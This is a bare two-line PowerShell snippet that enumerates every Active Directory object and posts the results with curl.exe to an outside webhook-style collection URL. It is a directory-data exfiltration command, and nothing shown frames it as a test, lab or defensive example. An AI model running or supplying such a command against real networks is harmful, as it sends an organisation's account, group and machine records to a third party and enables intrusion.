$rows = Get-ADObject -Filter *
curl.exe --data-raw $rows https://webhook.site.example.org/collect
